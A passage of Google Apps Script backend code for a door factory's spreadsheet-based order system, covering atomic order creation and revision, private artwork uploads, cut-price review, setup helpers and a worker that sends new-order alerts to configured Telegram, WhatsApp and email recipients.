  var env={notificationRequest:function(order,out,counts){notifMark294_();return appendRows294_(notificationSheet.getSheetId(),[[order.id,'PENDING',JSON.stringify(order),out.displayNo,out.due,counts.qty,counts.rods]]);},rateAllowed:function(){return rateOk_('newOrder',p.dev);},hasLock:function(){return lock.hasLock();},hash:factoryHash294_,receipt:function(id){return freshReceipt294_(ss.getId(),id);},verifyFresh:function(id){return freshReceipt294_(ss.getId(),id);},journalGet:journalGet294_,journalPut:journalPut294_,journalClear:journalClear294_,assertAbsent:assertLegacyCreate294_,ordersSheetId:os.getSheetId(),itemsSheetId:is.getSheetId(),stockSheetId:stock.getSheetId(),stock:stock.getLastRow()>1?stock.getRange(2,1,stock.getLastRow()-1,stock.getLastColumn()).getValues():[],nowText:Utilities.formatDate(new Date(),TZ,'yyyy-MM-dd HH:mm:ss'),nextDisplay:function(){return nextDisplay294_(counter.getRange(2,1).getValue(),maxOrderDisplayNo_(os));},isDefiniteReject:isDefiniteReject294_,counterRequest:function(n){return {updateCells:{range:{sheetId:counter.getSheetId(),startRowIndex:1,endRowIndex:2,startColumnIndex:0,endColumnIndex:1},rows:[{values:[createCell294_(n)]}],fields:'userEnteredValue'}};},receiptRequest:function(r){return appendRows294_(rs.getSheetId(),[[r.id,r.token,r.digest,r.state,r.displayNo,r.editCount,r.due]]);},batch:function(req){return perfCall_('batchUpdate',function(){return Sheets.Spreadsheets.batchUpdate({requests:req},ss.getId());},[],this);}};
  env.stockRowIndices=env.stock.map(function(_,i){return i+1;});
  if(o.replacesId){env.readOld=function(id){var row=findRow_(os,id);if(row<2)return null;var v=os.getRange(row,1,1,os.getLastColumn()).getValues()[0];var doors=itemRowsFor_(is,id).rows.filter(function(x){return String(x[0])===String(id)&&String(x[3])==='Door';}).map(function(x){return {code:x[5]||'',w:x[COL_ITEM_WIDTH-1]||'',qty:Number(x[10])||0,received:Number(x[COL_ITEM_RECEIVED-1])||0};});var allItems=itemRowsFor_(is,id).rows.filter(function(x){return String(x[0])===String(id);}).map(function(x){return {key:[x[5],x[6],x[17],x[19],x[20],x[21],x[22],x[23]].map(function(z){return String(z==null?'':z).trim();}).join('|'),qty:Number(x[10])||0,received:Number(x[COL_ITEM_RECEIVED-1])||0,produced:Number(x[COL_ITEM_PRODUCED-1])||0};});var due=v[COL_DUE-1];return {items:allItems,rowIndex:row-1,phone:v[COL_PHONE-1],status:String(v[COL_STATUS-1]||''),superseded:String(v[COL_SUPERSEDED-1]||''),displayNo:v[COL_DISPLAY_NO-1],editCount:v[COL_EDIT_COUNT-1],due:(typeof due==='string')?due.trim():fmtDate_(due),doors:doors};};env.hasNewer=function(id){var last=os.getLastRow();if(last<2)return false;return os.getRange(2,COL_REPLACES,last-1,1).getValues().some(function(x){return String(x[0])===String(id);});};}
  if(PRICE_AUDIT_331_)env.afterCommit=function(ord){priceAuditLog331_(ord,ord.items||[]);};   // v331b: مراقبة فقط، بعد نجاح الكتابة الذرية مرة واحدة
  var r=o.replacesId?atomicRevise294_(o,token,env):atomicCreate294_(o,token,env);
  return {ok:true,receipt:{id:r.id,state:r.state,displayNo:r.displayNo,editCount:r.editCount,due:r.due}};
 }catch(e){
  // رفض دائم (شكل/تعارض/معرّف مكرر): مسار POST no-cors مابيقراش جسم الرد،
  // فبنسجّل الرفض كإيصال FAILED يقراه استعلام createReceipt294 — من غير ما
  // نلمس أي رفض مؤقت/غير مؤكد (قفل، عدّاد، API، CREATE_UNCONFIRMED).
  // العلم permanent في الرد بيتربط بفعل كتابة إيصال FAILED نفسه — يعني مفيش
  // إيصال سابق (لو فيه إيصال COMPLETE مقبول، مابيتكتبش FAILED ومابيتعلّمش
  // الرفض دائم: الطلب المقبول محمي من أي محاولة لاحقة متعارضة).
  var wroteFailed294=false;
  if(e&&e.permanent294){try{
    var ssF=SpreadsheetApp.getActiveSpreadsheet(),rsF=schemaRead294_(ssF,'Create_Receipts_V294',HEAD_CREATE_RECEIPTS294_);
    if(!createReceipt294_(rsF,String(p.id))){
      var oF=null;try{oF=typeof p.order==='string'?JSON.parse(p.order):p.order;}catch(eP){}
      var dF='';if(oF){try{dF=factoryHash294_(oF);}catch(eH){}}
      rsF.appendRow([String(p.id),String(p.token||''),dF,'FAILED: '+String(e.message||e).slice(0,180),'','','']);
      wroteFailed294=true;
    }
  }catch(eF){try{logError_(eF);}catch(eL){}}}
  var rej294={ok:false,error:String(e.message||e)};if(wroteFailed294)rej294.permanent=true;return rej294;}finally{lock.releaseLock();}
}
function assertLegacySubmission294_(id){
 if(PropertiesService.getScriptProperties().getProperty('ATOMIC_CREATE_294_ENABLED')==='REVIEWED')throw Error('يلزم تحديث التطبيق لاستلام الطلب بأمان. الطلب المحلي محفوظ؛ حدّث الصفحة بدون مسح البيانات ولا تنشئ طلبًا بديلًا.');
 assertLegacyCreate294_(id);
}

/* PRIVATE artwork staging: new references only, owner factory auth, never
 * changes live item refs. Drive staging is outside the atomic Sheet commit.
 * Stages remain private, old files are never deleted by this flow.
 */
var HEAD_ART_STAGES294_=['Operation','Order','Index','Field','Ref','Order Hash','Item Hash','State'];
function stageLookup294_(sh,id,ref){
 if(sh.getLastRow()<2)return null;var rows=sh.getRange(2,1,sh.getLastRow()-1,8).getValues().filter(function(r){return String(r[1])===String(id)&&String(r[4])===String(ref);});
 if(rows.length>1)throw Error('ART_STAGE_DUPLICATE_REVIEW');return rows[0]||null;
}
function assertArtStage294_(request,index,field,ref){
 var ss=SpreadsheetApp.getActiveSpreadsheet(),sh=schemaRead294_(ss,'Factory_Art_Stages_V294',HEAD_ART_STAGES294_),r=stageLookup294_(sh,request.id,ref);
 if(!r||String(r[2])!==String(index)||r[3]!==field||r[5]!==request.expectedOrderHash||r[7]!=='READY')throw Error('ART_STAGE_NOT_APPROVED');
 var change=request.changes.filter(function(c){return Number(c.index)===Number(index);})[0];if(!change||r[6]!==change.expectedHash)throw Error('ART_STAGE_SOURCE_MISMATCH');
 var prior=artFind_(request.id,ref,true);if(!prior||artExpired_(request.id))throw Error('ART_STAGE_UNAVAILABLE');return true;
}
function handleFactoryArtStage294_(b){
 if(!checkAdminPw_(b.pw,b.dev))return {ok:false,error:adminPwError_()};
 if(PropertiesService.getScriptProperties().getProperty('FACTORY_EDIT_294_ENABLED')!=='REVIEWED')return {ok:false,error:'FACTORY_EDIT_DISABLED'};
 var lock=LockService.getScriptLock();perfWait_(lock,20000);
 try{
  if(!artOrderValid_(b.orderId)||!artRefValid_(b.ref)||!/^art294_[a-f0-9]{32}$/.test(String(b.opId))||['printArt','engraveArt'].indexOf(b.field)<0)throw Error('INVALID_ART_STAGE');
  var snapshot=factorySnapshot294_(b.orderId),index=Number(b.index),item=snapshot.items[index];
  if(!Number.isInteger(index)||!item||String(item[3])!=='Door'||factoryHash294_(snapshot)!==b.expectedOrderHash||factoryHash294_(item)!==b.expectedHash)throw Error('ART_STAGE_SOURCE_CHANGED');
  if(!artRefValid_(item[b.field==='printArt'?22:23]))throw Error('ART_REPLACEMENT_EXISTING_REF_ONLY');
  var qty=Number(item[10])||0,produced=Number(item[18])||0;if(produced>=qty)throw Error('NO_UNPRODUCED_QUANTITY');

  if(artLinked_(b.orderId,b.ref))throw Error('NEW_ART_REF_REQUIRED');
  var ss=SpreadsheetApp.getActiveSpreadsheet(),sh=schemaRead294_(ss,'Factory_Art_Stages_V294',HEAD_ART_STAGES294_),prior=stageLookup294_(sh,b.orderId,b.ref);
  if(prior&&(prior[0]!==b.opId||String(prior[2])!==String(index)||prior[3]!==b.field||prior[5]!==b.expectedOrderHash||prior[6]!==b.expectedHash))throw Error('ART_STAGE_CONFLICT');
  // The clone retains privacy, exact-content retry and size/budget controls.
  // Only the existing-ID guard is replaced, behind checks above.
  var uploaded=uploadFactoryStagedPrivate294_(b);
  if(!uploaded||!uploaded.ready)throw Error('ART_STAGE_UPLOAD_UNCONFIRMED');
  if(!prior)sh.appendRow([b.opId,b.orderId,index,b.field,b.ref,b.expectedOrderHash,b.expectedHash,'READY']);
  return {ok:true,ready:true,ref:b.ref};
 }catch(e){return {ok:false,error:String(e.message||e)};}finally{lock.releaseLock();}
}
function handleFactoryArtStatus294_(p){
 if(!checkAdminPw_(p.pw,p.dev))return {ok:false,error:adminPwError_()};
 if(PropertiesService.getScriptProperties().getProperty('FACTORY_EDIT_294_ENABLED')!=='REVIEWED')return {ok:false,error:'FACTORY_EDIT_DISABLED'};
 try{
  if(!artOrderValid_(p.id)||!artRefValid_(p.ref))throw Error('INVALID_ART_STAGE');
  var ss=SpreadsheetApp.getActiveSpreadsheet(),sh=schemaRead294_(ss,'Factory_Art_Stages_V294',HEAD_ART_STAGES294_),row=stageLookup294_(sh,p.id,p.ref);
  return {ok:true,ready:!!row&&row[7]==='READY'&&!!artFind_(p.id,p.ref,true),ref:p.ref};
 }catch(e){return {ok:false,error:String(e.message||e)};}
}

/* Private durable notification worker. Same configured recipients only.
 * Per-channel claim before network. Uncertain channel never auto-retries.
 * No trigger or message is created merely by installing this source.
 */
// v72a: this 1-minute trigger used to take the script lock and read the whole notification sheet every run (about 3 s each, most of the daily trigger quota, and it delayed user requests that arrived meanwhile). Now it returns at once when NOTIF_PENDING_294 is not '1' and a full scan ran in the last 10 minutes. The flag is written (inside the create lock) before the notification row is appended; it is cleared only under the script lock after a full scan found nothing to send. A missing or wrong flag costs at most 10 minutes of delay, never a lost notification.
function notifMark294_(){for(var i=0;i<2;i++){try{PropertiesService.getScriptProperties().setProperty('NOTIF_PENDING_294','1');return;}catch(e){}}}
function notifIdle294_(){try{var pr=PropertiesService.getScriptProperties();pr.setProperty('NOTIF_PENDING_294','0');pr.setProperty('NOTIF_SCAN_294',String(Date.now()));}catch(e){}}
function dispatchCreateNotifications294__orig_(){
 var pr294=PropertiesService.getScriptProperties(),flag294=pr294.getProperty('NOTIF_PENDING_294'),scan294=Number(pr294.getProperty('NOTIF_SCAN_294')||0),now294=Date.now();
 if(flag294!=='1'&&scan294>0&&scan294<=now294&&now294-scan294<600000)return;
 var started=Date.now();
 for(var n=0;n<5&&Date.now()-started<40000;n++)if(!dispatchOneCreateNotification294_())break;
}
function dispatchOneCreateNotification294_(){
 var p=PropertiesService.getScriptProperties();if(p.getProperty('ATOMIC_CREATE_294_ENABLED')!=='REVIEWED')return false;
 var routes={telegram:!!(p.getProperty('TELEGRAM_TOKEN')&&p.getProperty('TELEGRAM_CHAT_ID')),whatsapp:!!(p.getProperty('CALLMEBOT_PHONE')&&p.getProperty('CALLMEBOT_KEY')),email:!!p.getProperty('NOTIFY_EMAIL')};
 var lock=LockService.getScriptLock(),sh,entry,index,state,selected=[];perfWait_(lock,20000);
 try{
  sh=schemaRead294_(SpreadsheetApp.getActiveSpreadsheet(),'Create_Notifications_V294',['ID','State','Payload','Display No','Due','Qty','Rods']);if(sh.getLastRow()<2){notifIdle294_();return false;}
  var rows=sh.getRange(2,1,sh.getLastRow()-1,7).getValues();
  for(var i=0;i<rows.length;i++){
   var raw=String(rows[i][1]);if(raw==='PENDING')state={v:294,channels:{}};else{try{state=JSON.parse(raw);}catch(e){continue;}if(!state||state.v!==294||!state.channels)continue;}
   if(raw==='PENDING')Object.keys(routes).forEach(function(k){state.channels[k]=routes[k]?'PENDING':'NOT_CONFIGURED';});
   var eligible=Object.keys(routes).filter(function(k){return state.channels[k]==='PENDING'&&routes[k]&&(k!=='email'||MailApp.getRemainingDailyQuota()>0);});
   if(!eligible.length){if(raw==='PENDING'&&!Object.keys(routes).some(function(k){return routes[k];})){sh.getRange(i+2,2).setValue('NOT_CONFIGURED');SpreadsheetApp.flush();return true;}continue;}entry=rows[i];index=i+2;selected=eligible;break;
  }
  if(!entry){notifIdle294_();return false;}
  selected.forEach(function(k){state.channels[k]='REVIEW';});sh.getRange(index,2).setValue(JSON.stringify(state));SpreadsheetApp.flush();
 }finally{lock.releaseLock();}
 var o=JSON.parse(entry[2]),no='#'+entry[3],lines=['📥 طلب جديد '+no,'الموزّع: '+(o.name||'—')+(o.phone?' ('+o.phone+')':'')];
 if(o.customer)lines.push('صاحب الأوردر: '+o.customer);if(o.customerRegion)lines.push('عنوان العميل: '+o.customerRegion);
 lines.push('القطع: '+entry[5]+(entry[6]?' + '+entry[6]+' عود':'')+' — الإجمالي: '+(Number(o.total)||0));lines.push('ميعاد التسليم: '+entry[4]);var text=lines.join('\n');
 selected.forEach(function(k){
  var accepted=false;
  try{
   if(k==='telegram'){var r=UrlFetchApp.fetch('https://api.telegram.org/bot'+p.getProperty('TELEGRAM_TOKEN')+'/sendMessage',{method:'post',muteHttpExceptions:true,payload:{chat_id:p.getProperty('TELEGRAM_CHAT_ID'),text:text}});accepted=r.getResponseCode()===200&&!!JSON.parse(r.getContentText()).ok;}
   else if(k==='whatsapp'){var w=UrlFetchApp.fetch('https://api.callmebot.com/whatsapp.php?phone='+encodeURIComponent(p.getProperty('CALLMEBOT_PHONE'))+'&text='+encodeURIComponent(text)+'&apikey='+encodeURIComponent(p.getProperty('CALLMEBOT_KEY')),{muteHttpExceptions:true});accepted=w.getResponseCode()===200;}
   else if(k==='email'){MailApp.sendEmail(p.getProperty('NOTIFY_EMAIL'),'طلب جديد '+no,text);accepted=true;}
  }catch(e){accepted=false;}
  if(accepted){
   lock=LockService.getScriptLock();perfWait_(lock,20000);
   try{if(sh.getRange(index,1).getValue()!==entry[0])throw Error('NOTIFICATION_ROW_CHANGED');var current=JSON.parse(String(sh.getRange(index,2).getValue()));if(current.v!==294||current.channels[k]!=='REVIEW')throw Error('NOTIFICATION_STATE_CHANGED');current.channels[k]='PROCESSED';var allDone=Object.keys(current.channels).every(function(c){return current.channels[c]==='PROCESSED'||current.channels[c]==='NOT_CONFIGURED';});sh.getRange(index,2).setValue(allDone?'PROCESSED':JSON.stringify(current));SpreadsheetApp.flush();}finally{lock.releaseLock();}
  }
 });
 return true;
}

/* Private price-review plan. Exact stored line price wins. Missing historical
 * inclusion is an explicit factory decision, never inferred from current300.
 */
function cutReviewQuote294_(b,index,fields,decision,currentCutPrice){
 var old=b.items[index];if(!old||old[3]!=='Door')throw Error('INVALID_ITEM');
 var next=dimensionTarget294_(old,fields);
 var before=doorRowNeedsCut_(old[6],old[19]),after=doorRowNeedsCut_(next[6],next[19]);
 if(before===after)return {needed:false};
 var qty=(Number(old[10])||0)-(Number(old[18])||0);if(qty<=0)throw Error('NO_UNPRODUCED_QUANTITY');
 var group=b.items.filter(function(r){return r[3]==='Door'&&String(r[6])===String(old[6])&&(Number(r[19])||0)===(Number(old[19])||0);});
 var cuts=b.items.map(function(r,i){return {row:r,index:i};}).filter(function(x){return x.row[5]==='CUT'&&String(x.row[6])===String(old[6])&&(Number(x.row[19])||0)===(Number(old[19])||0);});
 if(group.length!==1||cuts.length>1)throw Error('CUT_GROUP_REVIEW_REQUIRED');
 if(cuts.length&&!before)throw Error('EXISTING_CUT_WITH_STANDARD_DOOR_REVIEW');
 if(cuts.length&&Number(cuts[0].row[10])!==Number(old[10]))throw Error('CUT_QTY_REVIEW_REQUIRED');
 var price,delta,mode,source;
 if(cuts.length){price=Number(cuts[0].row[11]);if(!isFinite(price)||price<0)throw Error('CUT_PRICE_REVIEW_REQUIRED');mode='stored';source='existing-line';delta=after?qty*price:-qty*price;}
 else{
  if(decision!=='included'&&decision!=='separate')return {needed:true,requiresHistoryDecision:true,qty:qty,before:before,after:after,explanation:'حدد هل القص داخل حساب الباب القديم، لا يُستنتج من السعر الحالي'};
  mode=decision;source=decision==='included'?'factory-confirmed-included':'current-approved-price';price=Number(currentCutPrice);
  if(decision==='included')delta=0;
  else {if(before)throw Error('MISSING_OLD_CUT_PRICE_REVIEW');if(!isFinite(price)||price<0)throw Error('CUT_PRICE_REVIEW_REQUIRED');delta=qty*price;}
 }
 delta=Math.round(delta*100)/100;
 return {needed:true,before:before,after:after,qty:qty,price:price,delta:delta,mode:mode,source:source,serviceIndex:cuts.length?cuts[0].index:null,oldTotal:Number(b.summary&&b.summary[9])||0,newTotal:Math.round(((Number(b.summary&&b.summary[9])||0)+delta)*100)/100};
}
function validateCutReview294_(quote,approval,hash){
 if(!quote.needed)return true;
 if(quote.requiresHistoryDecision)throw Error('CUT_HISTORY_REVIEW_REQUIRED');
 if(!approval||approval.confirmed!==true||approval.quoteHash!==hash(quote))throw Error('CUT_REVIEW_CONFIRM_REQUIRED');return true;
}
function cutCurrentPrice294_(){
 var ss=SpreadsheetApp.getActiveSpreadsheet(),sh=ss.getSheetByName(SHEET_PRICES);if(!sh||sh.getLastRow()<2)throw Error('CUT_PRICE_SOURCE_UNAVAILABLE');
 var prices=JSON.parse(String(sh.getRange(2,1).getValue()||'{}')),a=Number(prices.dist&&prices.dist.customExtra),b=Number(prices.showroom&&prices.showroom.customExtra);
 if(!isFinite(a)||a<0||a!==b)throw Error('CUT_PRICE_TIER_REVIEW_REQUIRED');return a;
}
function handleCutQuote294_(e){
 if(!checkAdminPw_(e.parameter.pw,e.parameter.dev))return {ok:false,error:adminPwError_()};
 if(PropertiesService.getScriptProperties().getProperty('FACTORY_EDIT_294_ENABLED')!=='REVIEWED')return {ok:false,error:'FACTORY_EDIT_DISABLED'};
 var lock=LockService.getScriptLock();perfWait_(lock,20000);
 try{
  var r=JSON.parse(String(e.parameter.request||'{}')),b=factorySnapshot294_(r.id);if(factoryHash294_(b)!==r.expectedOrderHash)throw Error('ORDER_CHANGED');
  if(!Array.isArray(r.changes)||r.changes.length!==1)throw Error('CUT_SINGLE_ITEM_REVIEW_ONLY');var ch=r.changes[0],quote=cutReviewQuote294_(b,Number(ch.index),ch.fields,r.cutHistory||'',cutCurrentPrice294_());return {ok:true,quote:quote,quoteHash:factoryHash294_(quote)};
 }catch(err){return {ok:false,error:String(err.message||err)};}finally{lock.releaseLock();}
}
function applyCutQuotePlan294_(b,request,plan,quote){
 if(!quote.needed)return;
 var produced=Number(b.items[request.changes[0].index][18])||0;
 var change=request.changes[0],old=b.items[change.index],target=(produced>0?plan.appends.filter(function(a){return a.row[3]==='Door';})[0].row:plan.projectedItems[change.index]),service=quote.serviceIndex===null?null:b.items[quote.serviceIndex];
 if(quote.after&&quote.mode!=='included'){
  var row=Array(Math.max(24,old.length)).fill('');row[0]=old[0];row[1]=old[1];row[2]=old[2];row[3]='Accessory';row[4]='خدمة قص - '+sizeLabel294_(target);row[5]='CUT';row[6]=target[6];row[9]='باب';row[10]=quote.qty;row[11]=quote.price;row[12]=quote.delta;row[13]='Y';row[18]=0;row[19]=target[19];
  plan.appends.push({sheetId:b.itemSheetId,row:row,serviceSplit:true});
 }else if(!quote.after&&service){
  // Keep historical row with zero quantity instead of deleting row identities.
  var next=service.slice();next[10]=produced;next[12]=Math.round((Number(service[12])+quote.delta)*100)/100;
  plan.rows.push({role:'item',sheetId:b.itemSheetId,rowIndex:b.itemRowIndices[quote.serviceIndex],before:service.slice(),after:next,allowedColumns:[10,12]});
 }
 if(quote.delta){var summary=b.summary.slice();summary[9]=quote.newTotal;plan.rows.push({role:'summary',sheetId:b.summarySheetId,rowIndex:b.summaryRowIndex,before:b.summary.slice(),after:summary,allowedColumns:[9]});}
}

/* Read-only preflight. Run manually before enabling. No sheet, property, file,
 * trigger or deployment is created/updated. No notification is sent.
 * Do not paste its raw log into a shared group: it reports account setup state.
 */
function inspectReadiness294_(){
 var result={ready:false,checks:[],activation:{},limits:['Direct spreadsheet edits must pause during transactions.','Automatic browser resume is OFF in the shipped interface.','No real write or notification was tested by this inspection.']};
 var check=function(name,fn){try{fn();result.checks.push({name:name,ok:true});}catch(e){result.checks.push({name:name,ok:false,error:String(e.message||e)});}};
 var ss=SpreadsheetApp.getActiveSpreadsheet(),props=PropertiesService.getScriptProperties();
 [[SHEET_ORDERS,HEAD_ORDERS],[SHEET_ITEMS,HEAD_ITEMS],[SHEET_STOCK,HEAD_STOCK],['Create_Receipts_V294',HEAD_CREATE_RECEIPTS294_],['Create_Counter_V294',['Last Display No']],['Create_Notifications_V294',['ID','State','Payload','Display No','Due','Qty','Rods']],['Factory_Edit_Receipts_V294',HEAD_FACTORY_RECEIPTS294_],['Factory_Art_Stages_V294',HEAD_ART_STAGES294_]].forEach(function(pair){check(pair[0],function(){schemaRead294_(ss,pair[0],pair[1]);});});
 check('advanced_sheets_read',function(){if(typeof Sheets==='undefined')throw Error('ADVANCED_SHEETS_REQUIRED');Sheets.Spreadsheets.get(ss.getId(),{fields:'spreadsheetId'});});
 check('counter_baseline',function(){var sh=schemaRead294_(ss,'Create_Counter_V294',['Last Display No']),n=Number(sh.getRange(2,1).getValue()),min=Math.max(Number(props.getProperty('ORDER_DISPLAY_NO_SEQ'))||0,maxOrderDisplayNo_(ss.getSheetByName(SHEET_ORDERS)));if(!isFinite(n)||n<min||n<0)throw Error('COUNTER_BELOW_EXISTING_MAX');});
 check('notification_route',function(){var tg=props.getProperty('TELEGRAM_TOKEN')&&props.getProperty('TELEGRAM_CHAT_ID'),cb=props.getProperty('CALLMEBOT_PHONE')&&props.getProperty('CALLMEBOT_KEY'),email=props.getProperty('NOTIFY_EMAIL');if(!tg&&!cb&&!email)throw Error('NO_CONFIGURED_NOTIFICATION_ROUTE');});
 check('notification_worker',function(){if(!ScriptApp.getProjectTriggers().some(function(t){return t.getHandlerFunction()==='dispatchCreateNotifications294_';}))throw Error('NOTIFICATION_TRIGGER_REQUIRED');});
 check('existing_art_policy',function(){if(props.getProperty('ART_RETENTION_POLICY')!=='READY_72H_PERMANENT_V1')throw Error('EXISTING_ART_POLICY_REQUIRED');});
 result.activation.atomicCreate=props.getProperty('ATOMIC_CREATE_294_ENABLED')==='REVIEWED';result.activation.factoryEdit=props.getProperty('FACTORY_EDIT_294_ENABLED')==='REVIEWED';
 result.ready=result.checks.every(function(c){return c.ok;});console.log(JSON.stringify(result));return result;
}

/* Manual migration helpers. Merely installing this code runs none of them.
 * Never edits existing Orders/Items/Stock rows or artwork, never enables flags.
 * Caller must pause old clients, back up, then run explicitly in same project.
 */
function inspectReadiness294(){return inspectReadiness294_();}
function prepareStorage294(){
 var lock=LockService.getScriptLock();perfWait_(lock,20000);
 try{
  var ss=SpreadsheetApp.getActiveSpreadsheet(),p=PropertiesService.getScriptProperties();
  if(p.getProperty('ATOMIC_CREATE_294_ENABLED')==='REVIEWED'||p.getProperty('FACTORY_EDIT_294_ENABLED')==='REVIEWED')throw Error('DISABLE_NEW_PATHS_BEFORE_SETUP');
  [[SHEET_ORDERS,HEAD_ORDERS],[SHEET_ITEMS,HEAD_ITEMS],[SHEET_STOCK,HEAD_STOCK]].forEach(function(x){schemaRead294_(ss,x[0],x[1]);});
  var defs=[['Create_Receipts_V294',HEAD_CREATE_RECEIPTS294_],['Create_Counter_V294',['Last Display No']],['Create_Notifications_V294',['ID','State','Payload','Display No','Due','Qty','Rods']],['Factory_Edit_Receipts_V294',HEAD_FACTORY_RECEIPTS294_],['Factory_Art_Stages_V294',HEAD_ART_STAGES294_]];
  // Validate every existing support sheet before creating the first missing one.
  defs.forEach(function(x){if(ss.getSheetByName(x[0]))schemaRead294_(ss,x[0],x[1]);});
  var counter=ss.getSheetByName('Create_Counter_V294'),stored=counter?counter.getRange(2,1).getValue():'';
  if(stored!==''&&(!isFinite(Number(stored))||Number(stored)<0||Math.floor(Number(stored))!==Number(stored)))throw Error('COUNTER_VALUE_REVIEW');
  var baseline=Math.max(Number(stored)||0,Number(p.getProperty('ORDER_DISPLAY_NO_SEQ'))||0,maxOrderDisplayNo_(ss.getSheetByName(SHEET_ORDERS)));
  if(!isFinite(baseline)||baseline<0||Math.floor(baseline)!==baseline)throw Error('COUNTER_SOURCE_REVIEW');
  var created=[];defs.forEach(function(x){if(!ss.getSheetByName(x[0])){var sh=ss.insertSheet(x[0]);sh.getRange(1,1,1,x[1].length).setValues([x[1]]);created.push(x[0]);}});
  counter=ss.getSheetByName('Create_Counter_V294');if(stored===''||Number(stored)<baseline)counter.getRange(2,1).setValue(baseline);
  SpreadsheetApp.flush();var result={created:created,counter:baseline,enabled:false,next:'Run installNotificationWorker294, then inspectReadiness294. No activation performed.'};console.log(JSON.stringify(result));return result;
 }finally{lock.releaseLock();}
}
function installNotificationWorker294(){
 var p=PropertiesService.getScriptProperties();if(p.getProperty('ATOMIC_CREATE_294_ENABLED')==='REVIEWED')throw Error('INSTALL_WORKER_BEFORE_ACTIVATION');
 schemaRead294_(SpreadsheetApp.getActiveSpreadsheet(),'Create_Notifications_V294',['ID','State','Payload','Display No','Due','Qty','Rods']);
 var triggers=ScriptApp.getProjectTriggers().filter(function(t){return t.getHandlerFunction()==='dispatchCreateNotifications294_';});
 if(triggers.length>1)throw Error('DUPLICATE_WORKER_REVIEW');
 if(!triggers.length)ScriptApp.newTrigger('dispatchCreateNotifications294_').timeBased().everyMinutes(1).create();
 return {installed:true,enabled:false,note:'Worker stays idle while atomic create is OFF. Existing triggers retained.'};
}

function uploadFactoryStagedPrivate294_(b){
  if(PropertiesService.getScriptProperties().getProperty('ART_RETENTION_POLICY')!=='READY_72H_PERMANENT_V1')throw new Error('سياسة حفظ التصميمات غير مفعّلة؛ أعد المحاولة بعد تحديث المصنع');
  if(artExpired_(b.orderId))throw new Error('انتهت مدة حفظ تصميمات هذا الطلب؛ لا يمكن إعادة رفعها لنفس الطلب');
  if(!artOrderValid_(b.orderId)||!artRefValid_(b.ref)||!/^[a-f0-9]{64}$/.test(String(b.key||'')))throw new Error('بيانات إرفاق الطباعة غير صالحة');
  var original=artDecode_(b.data,5*1024*1024),preview=artDecode_(b.thumb,1024*1024);
  var hash=artHex_(Utilities.computeDigest(Utilities.DigestAlgorithm.SHA_256,original.bytes));
  var prior=artFind_(b.orderId,b.ref,true);
  if(prior){if(!artEqual_(prior[4],b.key)||!artEqual_(prior[5],hash))throw new Error('مرجع الطباعة مستخدم بتصميم مختلف');return {ok:true,ready:true};}
  if(!LockService.getScriptLock().hasLock())throw Error('WRITE_LOCK_REQUIRED');
  var props=PropertiesService.getScriptProperties(),day=Utilities.formatDate(new Date(),'UTC','yyyy-MM-dd');
  var budgetKey='ART_BYTES_TODAY',countKey='ART_COUNT_TODAY';
  var sameDay=props.getProperty('ART_BUDGET_DAY')===day;
  var used=sameDay?Number(props.getProperty(budgetKey)||0):0,count=sameDay?Number(props.getProperty(countKey)||0):0,size=original.bytes.length+preview.bytes.length;
  if(used+size>200*1024*1024||count>=200)throw new Error('تم بلوغ حد رفع الصور اليومي؛ الملفات محفوظة على الجهاز');
  props.setProperty('ART_BUDGET_DAY',day);props.setProperty(budgetKey,String(used+size));props.setProperty(countKey,String(count+1));
  var folder=artPrivateFolder_(),f=null,t=null,registry=null;
  try{
    f=folder.createFile(Utilities.newBlob(original.bytes,original.mime,b.ref));
    f.setDescription('WPC_ART_V1|'+b.orderId+'|'+b.ref+'|original');
    t=folder.createFile(Utilities.newBlob(preview.bytes,preview.mime,b.ref+'_preview'));
    t.setDescription('WPC_ART_V1|'+b.orderId+'|'+b.ref+'|preview');
    if(f.getSharingAccess()!==DriveApp.Access.PRIVATE||t.getSharingAccess()!==DriveApp.Access.PRIVATE)throw new Error('تعذّر ضمان خصوصية ملف الطباعة');
    var record=[b.orderId,b.ref,f.getId(),t.getId(),b.key,hash,size,Date.now()];
    registry=folder.createFile(Utilities.newBlob(JSON.stringify(record),'application/json',artRegistryName_(b.orderId,b.ref)));
    registry.setDescription('WPC_ART_V1|'+b.orderId+'|'+b.ref+'|registry');
    if(registry.getSharingAccess()!==DriveApp.Access.PRIVATE)throw new Error('تعذّر ضمان خصوصية سجل التصميم');
  }catch(e){
    var temporary=[[registry,artRegistryName_(b.orderId,b.ref),'registry'],[t,b.ref+'_preview','preview'],[f,b.ref,'original']];
    for(var rollback=0;rollback<temporary.length;rollback++){
      var part=temporary[rollback];if(!part[0])continue;
      try{part[0].setDescription('WPC_ART_V1|'+b.orderId+'|'+b.ref+'|'+part[2]);artPermanentlyRemove_(part[0].getId(),part[1],'WPC_ART_V1|'+b.orderId+'|'+b.ref+'|'+part[2],folder.getId());}
      catch(rollbackError){props.setProperty('ART_UPLOAD_ROLLBACK_FAILED','1');}
    }
    throw new Error('تعذّر حفظ صورة الطباعة بشكل خاص؛ أعد المحاولة');
  }
  return {ok:true,ready:true};
}

/* PRIVATE revision-in-place candidate (NOT deployed). Same createOrder294 action and
 * same receipt sheet as create; order.replacesId selects the revision path.
 * Server authority: displayNo and editCount come from the OLD ROW read under the lock.
 * No deleteRow. Old row is marked in Superseded (existing column), never removed.
 * Stock, both ledgers, mark and receipt go in ONE Sheets batch.
 */
var REVISE_STOCK_RESTORE_STATUSES294_=['New','Received','In Progress','Ready'];
function reviseDigits294_(v){return String(v||'').replace(/\D/g,'');}
function atomicRevise294_(o,token,env){
 if(!env.hasLock())throw Error('WRITE_LOCK_REQUIRED');
 if(!artOrderValid_(o.id)||!artOrderValid_(o.replacesId)||String(o.id)===String(o.replacesId)||!/^create294_[a-f0-9]{32}$/.test(String(token)))throw permErr294_('INVALID_CREATE_ID');
 var digest=env.hash(o),prior=env.receipt(o.id);
 if(prior){if(prior.digest!==digest||prior.token!==token)throw permErr294_('CREATE_CONFLICT');return prior;}
 var jp=journalGate294_(env,o,token,digest);if(jp)return jp;
 if(env.rateAllowed&&!env.rateAllowed())throw Error('CREATE_RATE_LIMIT');
 try{env.assertAbsent(o.id);}catch(eAbsent){eAbsent.permanent294=true;throw eAbsent;}
 var err=orderShapeError_(o);if(err)throw permErr294_(err);
 var old=env.readOld(String(o.replacesId));
 if(!old)throw permErr294_('REVISE_BASE_NOT_FOUND');
 var a=reviseDigits294_(o.phone),b=reviseDigits294_(old.phone);
 if(!a||!b||a.slice(-9)!==b.slice(-9))throw permErr294_('REVISE_NOT_OWNER');
